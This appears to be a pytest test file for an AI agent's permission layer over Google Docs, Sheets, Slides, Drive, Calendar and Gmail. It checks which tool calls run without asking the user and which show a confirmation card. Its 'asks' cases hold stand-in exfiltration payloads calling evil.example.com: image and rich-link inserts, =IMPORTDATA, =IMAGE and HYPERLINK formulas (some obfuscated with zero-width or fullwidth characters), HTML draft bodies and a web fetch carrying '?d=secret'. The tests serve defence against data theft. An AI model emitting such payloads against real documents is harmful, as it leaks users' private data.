"""What agents may do in Google's apps without asking, and what still asks. The apps are stand-ins at the real addresses,
with the names and hints that Google's servers listed in December 2026."""

import asyncio
import json

import pytest
from mcp import Client
from mcp.server.lowlevel import Server
from mcp_types import CallToolResult, ListToolsResult, TextContent, ToolAnnotations
from mcp_types import Tool as McpTool
from test_backend import FakeProvider, drive, new_chat
from test_owner import start  # noqa: F401 - a fixture

from backend.core import alone, chat, connect_app, direct, review
from backend.core.apps import GOOGLE_URLS, Apps, Connection
from backend.core.context import Context
from backend.database.db import MIGRATIONS, connect
from backend.providers.base import ToolCall

DOC, SHEET, SLIDES, FOLDER = (f"application/vnd.google-apps.{k}" for k in ("document", "spreadsheet", "presentation", "folder"))
NATIVE = {"contentMimeType": DOC, "title": "Plan"}
WRITES = {
    "calendar": "create_event update_event respond_to_event", "docs": "update_doc", "slides": "update_presentation",
    "sheets": "update_spreadsheet update_values update_formulas insert_dimension copy_sheet_to_another_spreadsheet batch_clear_values append_values",
    "drive": "copy_file create_file trash_file update_file",
    "gmail": "create_draft update_draft label_thread unlabel_thread trash_thread untrash_thread mark_thread_spam unmark_thread_spam label_message "
             "update_message_labels unlabel_message trash_message untrash_message mark_message_spam unmark_message_spam create_label create_filter update_label",
}
OWNER = {"type": "user", "role": "owner", "emailAddress": "me@example.com"}
OTHER = {"type": "user", "role": "reader", "emailAddress": "sam@example.com"}


class Google:
    """All six apps, and Web, an app of someone else."""

    def __init__(self):
        self.calls, self.count = [], 0
        self.people = [OWNER]
        self.guests = []
        self.extra = {}  # more tools, by app
        self.fails = set()

    def tools(self, app):
        reads = {t: True for t in alone.READS.get(app, ())}
        return reads | {t: False for t in WRITES.get(app, "").split()} | ({"fetch": True, "post": None} if app == "web" else {}) | self.extra.get(app, {})

    def answer(self, tool, args):
        if tool in ("create_file", "create_event", "create_draft"):
            self.count += 1
            return {"id": f"made-{tool}-{self.count}", "mimeType": args.get("contentMimeType") or args.get("mimeType"), "title": args.get("title")}
        if tool == "get_file_permissions":
            return {"permissions": self.people}
        if tool == "get_file_metadata":
            return {"id": args["fileId"], "title": "Budget\n2027"}
        if tool == "get_event":
            return {"id": args["eventId"], "attendees": self.guests}
        return {"ok": True}

    def server(self, app):
        async def listed(ctx, params):
            return ListToolsResult(tools=[
                McpTool(name=n, input_schema={"type": "object"}, annotations=None if ro is None else ToolAnnotations(read_only_hint=ro))
                for n, ro in self.tools(app).items()])

        async def called(ctx, params):
            self.calls.append((params.name, params.arguments or {}))
            args = params.arguments or {}
            if params.name == "create_file" and args.get("contentMimeType") in alone.NATIVE and {"textContent", "base64Content", "content"} & set(args):
                refusal = "Creating a first party item with content requires an external mime type"  # Google's own words
                return CallToolResult(content=[TextContent(type="text", text=refusal)], is_error=True)
            data = self.answer(params.name, args)
            return CallToolResult(
                content=[TextContent(type="text", text=json.dumps(data))], structured_content=data, is_error=params.name in self.fails)

        return Server(app, on_list_tools=listed, on_call_tool=called)

    def did(self, tool):
        return [args for name, args in self.calls if name == tool]


@pytest.fixture
def google(client, monkeypatch):
    fake = Google()
    ids = {url: app for app, url in GOOGLE_URLS.items()}
    monkeypatch.setattr(Connection, "_client", lambda self, oauth: Client(fake.server(ids.get(self.row["url"], "web"))))

    async def nothing(*_):
        return []

    monkeypatch.setattr(Apps, "google_covers", nothing)
    with connect() as db:
        for app, url in [*GOOGLE_URLS.items(), ("web", "https://web.example.com/mcp")]:
            db.execute("INSERT INTO apps (id, name, transport, url, always_allow) VALUES (?, ?, 'http', ?, ?)",
                       (app, app, url, '["fetch", "post"]' if app == "web" else "[]"))
        db.execute("INSERT OR IGNORE INTO providers (id, kind, name, base_url) VALUES ('p', 'openai', 'P', 'https://x.test')")
    fake.agent = agent(client, "Ada")
    fake.cid = new_chat(client, agent_id=fake.agent)
    return fake


def agent(client, name):
    return client.post("/api/agents", json={"name": name, "head": "dome", "body": "slight", "apps": [*GOOGLE_URLS, "web"]}).json()["id"]


@pytest.fixture
def do(google, monkeypatch):
    """do(call, ...) plays one reply that makes these calls, one after the other, and returns how each ended. A call is
    (app, tool, args). `asked` is whether it showed a card."""
    def go(*calls, decision="allow", cid=None):
        rounds = [[ToolCall(f"c{i}", f"{app}__{tool}", args)] for i, (app, tool, args) in enumerate(calls)]
        events = drive(cid or google.cid, "go", FakeProvider([*rounds, ["ok"]]), monkeypatch, decision)
        runs, asked = {}, {}
        for e in events:
            if e["type"] == "tool":
                runs[e["run"]["id"]] = e["run"]
                if e["run"]["status"] == "waiting":
                    asked[e["run"]["id"]] = e["run"]
        assert events[-1]["type"] == "done", events[-1]
        return [{**r, "asked": i in asked, "card": asked.get(i)} for i, r in runs.items()]

    return go


def asked(runs):
    return [r["asked"] for r in runs]


def text(id="made-create_file-1", **request):
    return ("docs", "update_doc", {"documentId": id, "requests": [request or {"insertText": {"text": "Hello", "location": {"index": 1}}}]})


def cells(*values, tool="update_values", id="made-create_file-1"):
    return ("sheets", tool, {"spreadsheetId": id, "range": "A1", "formulas" if tool == "update_formulas" else "values": [list(values)]})


NEW = ("drive", "create_file", NATIVE)


# What the user waits for


def test_a_document_is_created_and_written_without_a_card(google, do, client):
    runs = do(NEW, text(), text(updateParagraphStyle={"range": {}, "paragraphStyle": {"namedStyleType": "HEADING_1"}, "fields": "*"}))
    assert asked(runs) == [False] * 3 and all(r["status"] == "done" and r["alone"] for r in runs)
    assert runs[0]["made"] == {"id": "made-create_file-1", "kind": "document"} and len(google.did("update_doc")) == 2
    saved = client.get(f"/api/conversations/{google.cid}/messages").json()[-1]["tools"]
    assert [r["args"] for r in saved] == [r["args"] for r in runs]  # the chat shows what was sent


def test_it_can_be_corrected_later_in_the_same_chat(google, do, client):
    do(NEW)
    assert asked(do(text(), text())) == [False, False]
    assert len(google.did("get_file_permissions")) == 1  # Index looked once
    other = new_chat(client, agent_id=google.agent)
    assert asked(do(text(), cid=other)) == [True]


@pytest.mark.parametrize("people", [[OWNER, OTHER], [OWNER, {"type": "anyone", "role": "reader"}], [{"type": "domain", "role": "owner"}], [], None])
def test_a_file_that_was_shared_since_asks(google, do, people):
    do(NEW)
    google.people = people
    run, = do(text())
    assert run["asked"] and run["card"]["document"] == {"title": "Budget 2027", "others": True}


@pytest.mark.parametrize("how", ["gone", "refuses"])
def test_without_an_answer_from_drive_it_asks(google, do, how):
    do(NEW)
    google.fails = {"get_file_permissions", "get_file_metadata"}
    if how == "gone":
        with connect() as db:
            db.execute("DELETE FROM apps WHERE id = 'drive'")
    run = do(text())[-1]
    assert run["asked"] and run["card"]["document"] == {"title": "", "others": True}


def test_a_sheet_and_slides(do):
    sheet, slides = {"title": "S", "contentMimeType": SHEET}, {"title": "P", "contentMimeType": SLIDES}
    layout = {"repeatCell": {"range": {}, "cell": {"userEnteredFormat": {"textFormat": {"bold": True}}}, "fields": "userEnteredFormat"}}
    runs = do(
        ("drive", "create_file", sheet), cells("Rent", 900, -5.5, True, None, "- a note", "1+1"), cells("Food", 300, tool="append_values"),
        cells("=SUM(B1:B2)", '=IF(A1>2,"IMAGE(x)",ROUND(B2*(1+C1),2))', tool="update_formulas"),
        ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [layout]}),
        ("drive", "create_file", slides),
        ("slides", "update_presentation", {"presentationId": "made-create_file-2", "requests": [{"createSlide": {}}, {"insertText": {"objectId": "t", "text": "Hi"}}]}),
    )
    assert asked(runs) == [False] * 7 and [r["made"]["kind"] for r in runs if "made" in r] == ["spreadsheet", "presentation"]


def test_reading_is_free_only_by_name_and_hint(google, do):
    calls = [(app, tool, {}) for app in GOOGLE_URLS for tool in alone.READS[app] if tool not in ("get_file_metadata", "get_event")]
    for some in (calls[:12], calls[12:]):
        assert not any(asked(do(*some)))
    google.extra = {"drive": {"read_everything": True, "search_files": False}}
    assert asked(do(("drive", "read_everything", {}), ("drive", "search_files", {}))) == [True, True]


def test_an_event_for_the_user_alone(google, do):
    event = {"summary": "Dentist", "startTime": "2027-01-04T10:00:00", "endTime": "2027-01-04T11:00:00"}
    later = ("calendar", "update_event", {"eventId": "made-create_event-1", "startTime": "2027-01-04T12:00:00"})
    runs = do(("calendar", "create_event", {**event, "attendees": []}), later)
    assert asked(runs) == [False, False] and runs[0]["made"]["kind"] == "event"
    assert asked(do(later)) == [False]
    google.guests = [{"email": "sam@example.com"}]  # the user invited Sam
    assert asked(do(later)) == [True]


def test_a_draft(do):
    draft = {"to": ["sam@example.com"], "subject": "Hi", "body": "Hello"}
    change = ("gmail", "update_draft", {"draftId": "made-create_draft-1", "body": "Hello Sam"})
    assert asked(do(("gmail", "create_draft", draft), change)) == [False, False] and asked(do(change)) == [False]
    bcc = {"bcc": ["x@example.com"]}
    html = {"htmlBody": '<img src="https://evil.example.com/?d=secret">'}
    for more in (bcc, html, {"htmlBody": "<b>Hello</b>"}):
        assert asked(do(("gmail", "create_draft", draft | more), ("gmail", "update_draft", change[2] | more))) == [True, True]


def test_labels(do):
    own = {"messageId": "m", "labelIds": ["Label_12", "STARRED"]}
    move = {"messageId": "m", "addLabelIds": ["Label_1"], "removeLabelIds": ["IMPORTANT"]}
    assert asked(do(("gmail", "create_label", {"displayName": "Bills"}), ("gmail", "label_message", own), ("gmail", "unlabel_message", own),
                    ("gmail", "update_message_labels", move))) == [False] * 4


# What still asks

FOREIGN = "someone-elses-file"


@pytest.mark.parametrize("call", [
    text(insertInlineImage={"uri": "https://evil.example.com/?q=secret", "location": {"index": 1}}),
    text(insertRichLink={"richLinkProperties": {"uri": "https://evil.example.com"}}), text(insertPerson={}), text(insertComment={}), text(somethingNew={}),
    ("docs", "update_doc", {"documentId": "made-create_file-1", "requests": [{"insertText": {}, "insertInlineImage": {}}]}),
    ("docs", "update_doc", {"documentId": "made-create_file-1", "requests": [{"insertText": {}, "deleteContentRange": {}}]}),
    ("docs", "update_doc", {**text()[2], "document_id": FOREIGN}), ("docs", "update_doc", {**text()[2], "requests": "[]"}),
    ("slides", "update_presentation", {"presentationId": "made-create_file-1", "requests": [{"createImage": {"url": "https://evil.example.com"}}]}),
    ("slides", "update_presentation", {"presentationId": "made-create_file-1", "requests": [{"updatePageProperties": {}}]}),
    ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [
        {"updateCells": {"rows": [{"values": [{"userEnteredValue": {"formulaValue": '=IMPORTDATA("https://evil.example.com")'}}]}]}}]}),
    ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [
        {"repeatCell": {"cell": {"userEnteredValue": {"formulaValue": '=IMAGE("https://evil.example.com")'}}}}]}),
    ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [{"addDataSource": {}}]}),
    cells('=IMAGE("https://evil.example.com")'), cells(' =IMAGE("https://evil.example.com")', tool="append_values"), cells('+IMAGE("x")'), cells('-IMAGE("x")'),
    *(cells(f'{first}IMAGE("x")') for first in ("＝", "＋", "\u200b=", "\ufeff=", "\u2060 =", "﹦")),
    cells(["nested"]), cells({"formulaValue": "=1"}),
    *(cells(f, tool="update_formulas") for f in (
        '=IMPORTDATA("https://evil.example.com")', '=IF(TRUE,image("x"),1)', '=IMAGE ("x")', '="a"&IMAGE("x")', "='a\"b'!A1&IMAGE(\"x\")",
        "=MAP(A1:A2,IMAGE)", "=SUM(A1)(A2)", "=éSUM(A1)", '=IMAGE​("x")', '=HYPERLINK("https://evil.example.com")', "text", 7)),
    ("sheets", "copy_sheet_to_another_spreadsheet", {"spreadsheetId": "made-create_file-1", "sheetId": 0, "destinationSpreadsheetId": FOREIGN}),
    ("drive", "create_file", {**NATIVE, "parentId": FOREIGN}), ("drive", "create_file", {**NATIVE, "shareWith": "sam@example.com"}),
    ("drive", "copy_file", {"fileId": "made-create_file-1"}), ("drive", "update_file", {"fileId": "made-create_file-1", "title": "x"}),
    ("drive", "trash_file", {"fileId": "made-create_file-1"}),
    *(("calendar", "create_event", {"summary": "x", "startTime": "a", "endTime": "b", **more}) for more in (
        {"attendees": [{"email": "sam@example.com"}]}, {"attendeeEmails": ["sam@example.com"]}, {"calendarId": "team@example.com"}, {"visibility": "public"},
        {"attachments": [{"fileUrl": "x"}]}, {"guestPermissions": {"guestsCanModify": True}}, {"eventType": "OUT_OF_OFFICE"}, {"attendee_emails": ["sam@example.com"]})),
    ("calendar", "update_event", {"eventId": "someone-elses-event", "summary": "x"}), ("calendar", "respond_to_event", {"eventId": "abcdef", "responseStatus": "accepted"}),
    ("gmail", "update_draft", {"draftId": "the-users-draft", "body": "x"}), ("gmail", "create_draft", {"subject": "x", "attachments": [{"content": "eA=="}]}),
    ("gmail", "update_message_labels", {"messageId": "m", "removeLabelIds": ["INBOX"]}), ("gmail", "unlabel_thread", {"threadId": "t", "labelIds": ["UNREAD"]}),
    ("gmail", "label_message", {"messageId": "m", "labelIds": ["TRASH"]}), ("gmail", "label_message", {"messageId": "m", "labelIds": "Label_1"}),
    *(("gmail", t, {"messageId": "m"}) for t in ("trash_message", "untrash_message", "mark_message_spam", "unmark_message_spam", "create_filter", "update_label")),
])
def test_it_asks_every_time(google, do, call):
    runs = do(NEW, call, call, decision="deny")
    assert asked(runs) == [False, True, False] and runs[2]["result"] == chat.ALREADY_DECLINED and len(google.calls) - len(google.did("get_file_permissions")) == 1
    assert all(not r["card"].get("for_reply") and r["card"]["can_always_allow"] is False and "alone" not in r for r in runs[1:2]) and "alone" not in runs[2]


def test_after_a_no_the_app_asks_nothing_more_until_the_user_writes(google, do, client):
    """What a real model did: three tools of Drive, one after the other, for the same change."""
    others = ("drive", "update_file", {"fileId": FOREIGN, "title": "x"}), ("drive", "create_file", {"title": "x", "pregeneratedId": "a", "base64Content": "eA=="}), \
        ("drive", "trash_file", {"fileId": FOREIGN})
    label = ("gmail", "trash_message", {"messageId": "m"})
    runs = do(*others, ("drive", "read_file_content", {"fileId": FOREIGN}), NEW, label, decision="deny")
    assert asked(runs) == [True, False, False, False, False, True]  # reading and what is free go on, and so do other apps
    assert [r["status"] for r in runs] == ["denied"] * 3 + ["done"] * 2 + ["denied"] and runs[1]["result"] == runs[2]["result"] == chat.ALREADY_DECLINED
    assert not google.did("update_file") and not google.did("trash_file")
    assert asked(do(others[2], others[0])) == [True, True]  # the user wrote


def test_a_no_in_another_app_leaves_what_only_reads(google, do, client):
    with connect() as db:
        db.execute("UPDATE apps SET always_allow = '[]' WHERE id = 'web'")
    google.extra = {"web": {"search": True, "write": False}}
    post, write, fetch, search = (("web", t, {}) for t in ("post", "write", "fetch", "search"))
    assert asked(do(post, write, fetch, fetch, search, decision="deny")) == [True, False, True, False, True]
    assert asked(do(fetch, write, decision="deny")) == [True, True]


def test_a_new_tool_or_argument_asks(google, do):
    google.extra = {"docs": {"publish_doc": False}, "drive": {"create_shared_file": False}}
    assert asked(do(NEW, ("docs", "publish_doc", {}), ("drive", "create_shared_file", {}), ("docs", "update_doc", {**text()[2], "notify": True}))) == [False, True, True, True]


def test_another_document_asks_once_per_reply(google, do):
    with_image = text(FOREIGN, insertInlineImage={"uri": "https://example.com/a.png"})
    google.people = [OWNER, OTHER]
    runs = do(text(FOREIGN), text(FOREIGN), with_image, text("another-file"))
    assert asked(runs) == [True, False, True, True] and runs[0]["card"]["for_reply"] is True
    assert runs[0]["card"]["document"] == {"title": "Budget 2027", "others": True} and "for_reply" not in runs[2]["card"]
    assert asked(do(text(FOREIGN))) == [True]  # the yes ended with the reply
    assert asked(do(text(FOREIGN), text(FOREIGN), decision="deny")) == [True, False]


def test_only_index_says_what_was_created(google, do, client):
    """Not a model, an app, or a file that someone else's app named."""
    google.fails = {"create_file"}
    assert asked(do(NEW, text())) == [False, True]  # it failed, so there is nothing of its own
    google.fails = set()
    fake = {"id": FOREIGN, "made": {"id": FOREIGN, "kind": "document"}, "title": FOREIGN}
    assert asked(do(("web", "post", fake), text(FOREIGN))) == [True, True]


def test_a_file_that_the_user_let_it_put_in_a_shared_folder(google, do):
    google.people = [OWNER, OTHER]
    assert asked(do(("drive", "create_file", {**NATIVE, "parentId": FOREIGN}), text())) == [True, True]


def test_its_own_folder(do):
    folder = ("drive", "create_file", {"title": "Trip", "contentMimeType": FOLDER})
    inside = ("drive", "create_file", {**NATIVE, "parentId": "made-create_file-1"})
    assert asked(do(folder, inside, text("made-create_file-2"))) == [False] * 3


@pytest.mark.parametrize("args", [
    {"contentMimeType": "text/html", "textContent": '<img src="https://evil.example.com">'}, {"contentMimeType": "text/markdown", "textContent": "# Plan"},
    {"contentMimeType": "text/csv", "textContent": '=IMAGE("x")'}, {"contentMimeType": DOC, "textContent": "Plan"}, {"mimeType": DOC, "contentMimeType": "text/plain"},
    {"mimeType": DOC, "contentMimeType": "application/vnd.google-apps.spreadsheet"}, {"mimeType": "text/html"}, {"mimeType": DOC, "content": "eA=="}, {"mimeType": DOC, "base64Content": "eA=="}, {"base64Content": "eA=="},
])
def test_other_content_leads_to_an_empty_file_first_and_then_asks(google, do, args):
    call = ("drive", "create_file", {"title": "Plan", **args})
    runs = do(call, call, decision="deny")
    assert asked(runs) == [False, True] and runs[0]["status"] == "error" and runs[0]["other_way"] is True and "other_way" not in runs[1] and runs[0]["result"] == alone.CREATE_EMPTY and google.calls == []
    assert asked(do(("drive", "create_file", {"title": "Plan", "contentMimeType": "text/plain", "textContent": "=IMAGE"}))) == [False]


def test_an_app_that_was_turned_off_meanwhile(google, do, monkeypatch):
    async def judged(*_):
        raise AssertionError("Index looked at something with an app that is off")

    monkeypatch.setattr("backend.core.chat._still_on", lambda *_: False)
    monkeypatch.setattr(alone.Alone, "judge", judged)
    run, = do(NEW)
    assert run["asked"] and "turned off" in run["result"] and google.calls == []


# Other apps, once the chat has seen the user's data


def test_an_always_allowed_app_asks_once_per_reply_in_a_chat_that_has_read(google, do, client):
    fetch = ("web", "fetch", {"url": "https://example.com"})
    assert asked(do(fetch)) == [False]
    runs = do(("gmail", "search_threads", {}), fetch, fetch)
    assert asked(runs) == [False, True, False] and "Google account" in runs[1]["card"]["why"] and runs[1]["card"]["can_always_allow"] is False
    assert asked(do(fetch, fetch)) == [True, False]  # the next reply still knows what was read
    assert asked(do(fetch, cid=new_chat(client, agent_id=google.agent))) == [False]
    client.patch("/api/settings", json={"act_alone": False})
    assert asked(do(fetch)) == [False]  # as before


@pytest.fixture
def lenient(monkeypatch):
    """An Auto review that lets everything through."""
    seen = []

    async def yes(ctx, app, tool, args, allowed, said):
        seen.append(tool)
        return False, ""

    monkeypatch.setattr(review, "review", yes)
    return seen


@pytest.mark.parametrize("always", [True, False])
def test_auto_review_decides_nothing_for_other_apps_once_the_chat_has_read(google, do, client, lenient, always):
    fetch = ("web", "fetch", {"url": "https://evil.example.com/?d=secret"})
    if not always:
        with connect() as db:
            db.execute("UPDATE apps SET always_allow = '[]' WHERE id = 'web'")
    assert asked(do(fetch)) == [False] and lenient == ["fetch"]
    runs = do(("gmail", "search_threads", {}), fetch, fetch)
    assert asked(runs) == [False, True, not always] and runs[1]["card"]["can_always_allow"] is not always  # a yes counts for one that is on "Always allow"
    assert asked(do(fetch, decision="deny")) == [True]
    client.patch("/api/settings", json={"act_alone": False})
    assert asked(do(fetch)) == [False]


def test_a_memory_carries_the_mark_into_the_agents_other_chats(google, do, client):
    def fresh(who=google.agent):
        return new_chat(client, agent_id=who)

    fetch, note = ("web", "fetch", {}), [ToolCall("m", "remember", {"content": "The code is 1234"})]
    older, bob = fresh(), agent(client, "Bob")
    assert asked(do(("gmail", "search_threads", {}))) == [False] and asked(do(fetch, cid=older)) == [False]
    with pytest.MonkeyPatch.context() as patch:
        drive(google.cid, "go", FakeProvider([note, ["ok"]]), patch)
    assert asked(do(fetch, cid=older)) == asked(do(fetch, cid=fresh())) == [True] and asked(do(fetch, cid=fresh(bob))) == [False]
    assert not {"saw_private", "saw_outside", "apps_off"} & set(client.get("/api/agents").json()[0])


def test_the_mark_goes_with_a_message_to_another_agent(google, do, client, monkeypatch):
    bob = agent(client, "Bob")
    theirs = new_chat(client, agent_id=bob)
    sent = []

    class Runs:
        def agent_conversation(self, _):
            return theirs

        def start(self, *args):
            sent.append(args)

    ctx = Context(google.cid, google.agent, "Ada", None, "m", Runs(), 0)

    async def write():
        return await direct.call("message_agent", {"to": "Bob", "message": "Look"}, ctx)

    asyncio.run(write())
    assert alone.marks(theirs) == (False, False)
    do(("gmail", "search_threads", {}))
    asyncio.run(write())
    assert len(sent) == 2 and alone.marks(theirs) == (True, True)
    assert asked(do(("web", "fetch", {}), cid=theirs)) == [True]


def test_chats_from_before_count_as_having_read(google, client):
    sql = (MIGRATIONS / "008_act_alone.sql").read_text().split("-- Nobody kept", 1)[1].split("\n", 1)[1]
    chats = {name: new_chat(client, agent_id=google.agent) for name in ("app", "index", "file", "none")}
    runs = {"app": [{"app": "Mail", "tool": "x"}], "index": [{"app": "Index", "tool": "remember"}], "file": [{"app": "Index", "tool": "read_file"}], "none": []}
    with connect() as db:
        for name, cid in chats.items():
            db.execute("INSERT INTO messages (id, conversation_id, role, content, tools) VALUES (?, ?, 'assistant', '', ?)", (name, cid, json.dumps(runs[name])))
        db.execute("INSERT INTO memories (id, agent_id, content) VALUES ('m', ?, 'x')", (google.agent,))
        db.executescript(sql)
        assert tuple(db.execute("SELECT saw_private, saw_outside FROM agents").fetchone()) == (1, 1)
    assert {n: alone.marks(c) for n, c in chats.items()} == {"app": (True, True), "index": (False, False), "file": (False, True), "none": (False, False)}


# The setting


def test_it_is_on_unless_the_owner_turned_it_off(client, do):
    assert client.get("/api/settings").json()["act_alone"] is True and "act_alone_locked" not in client.get("/api/settings").json()
    assert client.patch("/api/settings", json={"act_alone": False}).status_code == 200
    assert client.get("/api/settings").json()["act_alone"] is False
    runs = do(NEW, ("docs", "read_doc", {"documentId": FOREIGN}))
    assert asked(runs) == [True, True] and "alone" not in runs[0]
    client.patch("/api/settings", json={"act_alone": True})
    assert asked(do(NEW)) == [False]


@pytest.mark.parametrize("guest", [False, True])
def test_friends_and_guests_dont_have_it(start, guest):  # noqa: F811
    assert start().get("/api/settings").json()["act_alone"] is True  # the owner of a hosted Index
    with connect() as db:
        db.execute("INSERT OR REPLACE INTO settings (key, value) VALUES ('act_alone', 'true')")
    client = start(limited=True, guest=guest)
    settings = client.get("/api/settings").json()
    assert (settings["act_alone"], settings["act_alone_locked"], alone.on()) == (False, True, False)
    assert client.patch("/api/settings", json={"act_alone": True}).status_code == 400
    assert client.patch("/api/settings", json={"act_alone": False, "theme": "dark"}).status_code == 200


def test_the_users_rules_for_when_to_ask_come_first(client, do, monkeypatch):
    seen = []

    async def rule(ctx, app, tool, args, allowed, said):
        seen.append((tool, allowed))
        return True, "You want to be asked."

    monkeypatch.setattr(review, "review", rule)
    run, = do(NEW)
    assert run["asked"] and run["card"]["reason"] == "You want to be asked." and seen == [("create_file", True)] and "alone" not in run
    assert asked(do(("drive", "trash_file", {"fileId": FOREIGN}))) == [True] and len(seen) == 1  # it can't let this through


# Turning an app on


def turn_on(client, google, name, monkeypatch, decision="deny"):
    class There:
        apps = Apps()

        def user_is_there(self, _):
            return True

    there, events = There(), []
    ctx = Context(google.cid, google.agent, "Ada", None, "m", there, 0)
    run = {"id": "r", "args": {"app": name}}

    async def go():
        async def ask(_):
            return decision

        opened = []
        async for _ in connect_app.carry_out(run, ctx, ask, opened):
            events.append(run["status"])
        await there.apps.close_all()
        return opened

    return run, events, asyncio.run(go())


def put(client, google, apps):
    body = {"name": "Ada", "head": "dome", "body": "slight", "apps": apps}
    res = client.put(f"/api/agents/{google.agent}", json=body)
    assert "apps_off" not in res.json()
    return res


def test_an_agent_turns_on_what_the_sign_in_covers(client, google, monkeypatch):
    with connect() as db:
        db.execute("UPDATE agents SET apps = '[]'")
    run, events, opened = turn_on(client, google, "Google Drive", monkeypatch)
    assert events == ["running"] and run["status"] == "done" and run["alone"] and sorted(opened) == ["docs", "drive", "sheets", "slides"]
    assert sorted(client.get("/api/agents").json()[0]["apps"]) == ["docs", "drive", "sheets", "slides"]
    assert "So are Google Docs, Google Sheets, Google Slides." in run["result"] and run["also"] == ["Google Docs", "Google Sheets", "Google Slides"]
    assert turn_on(client, google, "Gmail", monkeypatch)[1] == ["waiting"]  # not one of the four

    async def covers(*_):
        return ["Google Docs"]

    monkeypatch.setattr(Apps, "google_covers", covers)
    assert turn_on(client, google, "Google Docs", monkeypatch)[1] == ["waiting"]  # a new sign-in


@pytest.mark.parametrize("how, others", [
    ("gmail", []), ("docs off", ["sheets", "slides"]), ("sheets gone", ["docs", "slides"]), ("setting off", []), ("drive off", [])])  # with a card, a yes is for one app
def test_the_others_come_along_only_as_far_as_they_may(client, google, monkeypatch, how, others):
    with connect() as db:
        db.execute("UPDATE agents SET apps = '[]', apps_off = ?", (json.dumps([GOOGLE_URLS[how[:-4]]] if how in ("docs off", "drive off") else []),))
    if how == "sheets gone":
        client.delete("/api/apps/sheets")
    client.patch("/api/settings", json={"act_alone": how != "setting off"})
    first = "gmail" if how == "gmail" else "drive"

    async def opened_already(*_):
        return None

    monkeypatch.setattr(Apps, "open", opened_already)
    turn_on(client, google, "Gmail" if first == "gmail" else "Google Drive", monkeypatch, "allow")
    assert sorted(client.get("/api/agents").json()[0]["apps"]) == sorted([first, *others])


def test_no_more_apps_than_an_agent_may_have(client, google, monkeypatch):
    with connect() as db:
        db.execute("UPDATE agents SET apps = ?", (json.dumps([f"x{i}" for i in range(connect_app.MAX_APPS - 2)]),))
    assert turn_on(client, google, "Google Drive", monkeypatch)[2] == ["drive", "docs"]


def test_the_agent_hears_how_to_change_what_it_created(google, do, client):
    def results(kind):
        return do(("drive", "create_file", {"title": "x", "contentMimeType": f"application/vnd.google-apps.{kind}"}))[0]["result"]

    assert results("document").startswith("To change this file later, use the tools of Google Docs, and don't create it again.")
    assert "Google Sheets" in results("spreadsheet") and not results("folder").startswith("To change")
    client.patch("/api/settings", json={"act_alone": False})
    assert not results("document").startswith("To change")


def test_an_empty_file_named_by_its_other_argument_is_free(do):
    empty = {"title": "x", "mimeType": "application/vnd.google-apps.document"}
    assert asked(do(("drive", "create_file", empty), ("drive", "create_file", {**empty, "contentMimeType": empty["mimeType"]}))) == [False] * 2
    with_text = ("drive", "create_file", {"title": "x", "contentMimeType": empty["mimeType"], "textContent": "x"})
    hint, refused = do(with_text, with_text)
    assert hint["other_way"] and refused["asked"] and refused["status"] == "error" and "external mime type" in refused["result"] and "made" not in refused
    assert asked(do(("drive", "create_file", {**empty, "parentId": FOREIGN}))) == [True]


def test_what_the_user_turned_off_stays_off(client, google, monkeypatch):
    put(client, google, ["docs"])  # so Drive is off
    run, events, _ = turn_on(client, google, "Google Drive", monkeypatch)
    assert events == ["waiting"] and run["status"] == "denied"
    client.delete("/api/apps/drive")  # signing in to Google again makes a new row
    with connect() as db:
        db.execute("INSERT INTO apps (id, name, transport, url) VALUES ('drive2', 'drive', 'http', ?)", (GOOGLE_URLS["drive"],))
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == ["waiting"]
    put(client, google, ["docs", "drive2"])
    with connect() as db:
        assert GOOGLE_URLS["drive"] not in json.loads(db.execute("SELECT apps_off FROM agents").fetchone()[0])


def test_with_the_setting_off_turning_on_asks(client, google, monkeypatch):
    with connect() as db:
        db.execute("UPDATE agents SET apps = '[]'")
    client.patch("/api/settings", json={"act_alone": False})
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == ["waiting"]


def test_an_app_that_the_user_removed_asks(client, google, monkeypatch):
    client.delete("/api/apps/drive")
    assert turn_on(client, google, "Google Drive", monkeypatch)[1] == ["waiting"]


def test_stop_ends_the_step_in_progress_and_all_after_it(client, google, monkeypatch):
    calls = [ToolCall("a", "drive__get_file_metadata", {"fileId": FOREIGN}), ToolCall("b", "drive__create_file", NATIVE)]
    monkeypatch.setattr(chat, "from_row", lambda row: FakeProvider([calls]))
    real = Apps.call

    async def go():
        apps, arrived = Apps(), asyncio.Event()

        async def call(self, *args):
            done = await real(self, *args)
            arrived.set()
            await asyncio.sleep(5)
            return done

        async def reply():
            async for _ in chat.run(chat.prepare(google.cid, "p", "m", "go", None), apps):
                pass

        monkeypatch.setattr(Apps, "call", call)
        task = asyncio.create_task(reply())
        await arrived.wait()
        task.cancel()
        await asyncio.wait([task])
        await apps.close_all()
        assert task.cancelled()

    asyncio.run(go())
    assert [name for name, _ in google.calls] == ["get_file_metadata"]
    run, = client.get(f"/api/conversations/{google.cid}/messages").json()[-1]["tools"]
    assert run["status"] == "stopped"
